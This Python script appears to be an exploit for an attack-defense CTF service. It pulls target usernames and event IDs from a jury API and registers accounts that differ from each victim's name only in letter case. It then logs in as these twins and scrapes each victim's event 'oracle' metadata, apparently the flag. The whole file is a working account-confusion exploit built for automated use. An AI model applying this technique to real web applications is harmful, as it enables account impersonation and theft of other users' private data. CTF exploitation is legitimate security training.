import hashlib
import json
import re
import sys
from typing import Any, Optional
from urllib.parse import urlparse

import requests
from bs4 import BeautifulSoup

JURY_IP = "10.10.10.10"
IP = sys.argv[1]
BASE_APP = f"http://{IP}:10000"
ATTACK_DATA_KEY = "pickme-full-house"
REQUEST_TIMEOUT = 15
ORACLE_META_PATTERN = re.compile(r"meta:\s*(.+)")
PSWD_SALT = "prikol"


def fetch_targets() -> list[dict[str, Any]]:
    response = requests.get(
        f"http://{JURY_IP}/api/client/attack_data",
        timeout=REQUEST_TIMEOUT,
    )
    response.raise_for_status()
    payload = response.json()
    raw_items = payload.get(ATTACK_DATA_KEY, {}).get(IP, [])
    targets: list[dict[str, Any]] = []
    for raw_item in raw_items:
        if isinstance(raw_item, str):
            item = json.loads(raw_item.replace("'", '"'))
        else:
            item = raw_item
        if item.get("user") and item.get("event_id"):
            targets.append(item)
    return targets


def _case_twin(username: str) -> str:
    for index, char in enumerate(username):
        swapped = char.swapcase()
        if swapped != char:
            return username[:index] + swapped + username[index + 1 :]
    return ""


def register_player(session: requests.Session, username: str, password: str) -> bool:
    try:
        response = session.post(
            f"{BASE_APP}/register",
            data={"user": username, "pwd": password, "pwd2": password},
            allow_redirects=False,
            timeout=REQUEST_TIMEOUT,
        )
    except requests.RequestException:
        return False
    return (
        response.status_code == 302
        and "login" in response.headers.get("Location", "")
    )


def login_player(session: requests.Session, username: str, password: str) -> bool:
    try:
        response = session.post(
            f"{BASE_APP}/login",
            data={"user": username, "pwd": password},
            allow_redirects=False,
            timeout=REQUEST_TIMEOUT,
        )
    except requests.RequestException:
        return False
    if response.status_code != 302:
        return False
    return urlparse(response.headers.get("Location", "")).path == "/"


def extract_oracle_meta(session: requests.Session, event_id: str) -> Optional[str]:
    try:
        response = session.get(
            f"{BASE_APP}/event/{event_id}/oracle",
            timeout=REQUEST_TIMEOUT,
        )
    except requests.RequestException:
        return None
    if response.status_code != 200:
        return None
    page = BeautifulSoup(response.text, "html.parser")
    element = page.find(id="oracle-meta")
    if element is None:
        return None
    oracle_text = element.get_text()
    match = ORACLE_META_PATTERN.search(oracle_text)
    if match is not None:
        return match.group(1).strip()
    return oracle_text.strip()


def main() -> None:
    try:
        targets = fetch_targets()
    except (requests.RequestException, ValueError, KeyError) as exc:
        print(f"не удалось получить attack_data: {exc}", file=sys.stderr)
        return

    for item in targets:
        event_id = str(item["event_id"])
        username = _case_twin(str(item["user"]))
        if not username:
            print(f"{event_id}: нет букв в имени автора", file=sys.stderr)
            continue
        password = hashlib.sha256(
            f"{PSWD_SALT}:{username}".encode("utf-8")
        ).hexdigest()[:24]
        session = requests.Session()
        registered = register_player(session, username, password)
        if not registered and not login_player(session, username, password):
            print(f"{event_id}: не удалось войти под {username}", file=sys.stderr)
            continue
        if registered and not login_player(session, username, password):
            print(f"{event_id}: не удалось войти под {username}", file=sys.stderr)
            continue
        meta = extract_oracle_meta(session, event_id)
        if meta is None:
            print(f"{event_id}: не удалось получить meta из оракула", file=sys.stderr)
            continue
        print(meta)


if __name__ == "__main__":
    main()
